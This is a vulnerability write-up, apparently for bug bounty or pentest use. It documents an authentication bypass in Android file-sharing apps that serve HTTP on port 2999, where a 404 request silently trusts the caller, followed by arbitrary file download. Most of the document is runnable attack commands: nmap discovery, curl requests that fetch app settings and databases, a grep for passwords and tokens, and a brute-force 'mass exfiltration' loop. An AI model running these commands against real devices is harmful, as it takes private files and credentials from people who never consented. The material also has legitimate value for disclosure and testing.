# Android File-Sharing HTTP Server: Auth Bypass via 404 Response + Arbitrary File Download

## Overview

Some Android file-sharing apps run local HTTP server (port 2999) for peer-to-peer transfers and implement device auth via a recognized-clients list. Logic error in 404 handling causes server to return HTTP 200 and silently register requesting device as trusted — bypassing auth. Once authenticated, missing `msgid` validation allows any recognized client to retrieve arbitrary files by path or MediaStore ID.

## Indicators

- App runs HTTP server on port 2999 (detectable via `nmap -p 2999`)
- Requests to non-existent paths return HTTP 200 with empty body instead of 404
- App creates open Wi-Fi hotspots with predictable SSIDs
- Download endpoint accepts `metadataid` parameter with raw filesystem paths, no sanitization
- `msgid` parameter present but not enforced server-side

## Exploitation

1. Discover target server:

```bash
nmap -p 2999 --open 192.168.x.x/24
```

2. Auth bypass:

```bash
curl http://192.168.x.x:2999/DontExist
# Returns HTTP 200, empty body — attacker's IP now trusted
```

3. Download arbitrary files:

```bash
curl "http://192.168.x.x:2999/download?metadatatype=file&metadataid=%2Fdata%2Fdata%2F<app.package.name>%2Fshared_prefs%2FSettings.xml&filetype=raw"

curl "http://192.168.x.x:2999/download?metadatatype=file&metadataid=%2Fdata%2Fdata%2F<app.package.name>%2Fdatabases%2Fmediastore.db&filetype=raw"
```

4. Brute-force MediaStore IDs:

```bash
for id in $(seq 1 5000); do
  curl -s -o "file_$id" "http://192.168.x.x:2999/download?metadatatype=photo&metadataid=$id&filetype=raw"
done
```

5. Parse `mediastore.db` (SQLite) for full filesystem paths, then download each.

## HTTP Examples

**Auth bypass:**
```http
GET /DontExist HTTP/1.1
Host: 192.168.x.x:2999

HTTP/1.1 200 OK
Content-Length: 0
```

**Arbitrary file download:**
```http
GET /download?metadatatype=file&metadataid=%2Fdata%2Fdata%2F<app.package.name>%2Fshared_prefs%2FSettings.xml&filetype=raw HTTP/1.1

HTTP/1.1 200 OK
<?xml version='1.0'?>
<map><string name="hotspot_password">...</string></map>
```

**MediaStore ID brute-force:**
```http
GET /download?metadatatype=photo&metadataid=42&filetype=raw HTTP/1.1
```

## Validation

### CONFIRM

```bash
curl -v http://192.168.x.x:2999/DontExist
# Look for: HTTP 200, zero-length body
# Then attempt authenticated endpoint — success confirms bypass
```

### EXPLOIT

```bash
curl -o Settings.xml "http://192.168.x.x:2999/download?metadatatype=file&metadataid=%2Fdata%2Fdata%2F<app.package.name>%2Fshared_prefs%2FSettings.xml&filetype=raw"
strings Settings.xml | grep -iE 'password|token|key|secret'

curl -o mediastore.db "http://192.168.x.x:2999/download?metadatatype=file&metadataid=%2Fdata%2Fdata%2F<app.package.name>%2Fdatabases%2Fmediastore.db&filetype=raw"
sqlite3 mediastore.db "SELECT path FROM media_info LIMIT 50;"
```

### POC — Mass exfiltration

```bash
mkdir exfil && cd exfil
for id in $(seq 1 5000); do
  curl -s -o "file_$id" "http://192.168.x.x:2999/download?metadatatype=photo&metadataid=$id&filetype=raw"
done
find . -empty -delete
echo "Files recovered: $(ls | wc -l)"
```

## Key Takeaways

- 404 error handler returns 200 and performs device registration as side effect — classic confused-deputy.
- Where to look: any Android app running local HTTP server. Focus on port 2999, custom TCP channels (port 55283), apps creating open Wi-Fi hotspots.
- Sensitive paths: `shared_prefs/Settings.xml` (may contain Wi-Fi password), `databases/mediastore.db`, transfer history.
- **Severity: P1** — auth bypass + arbitrary file read = unauthenticated access to all data readable by app process, no user interaction.
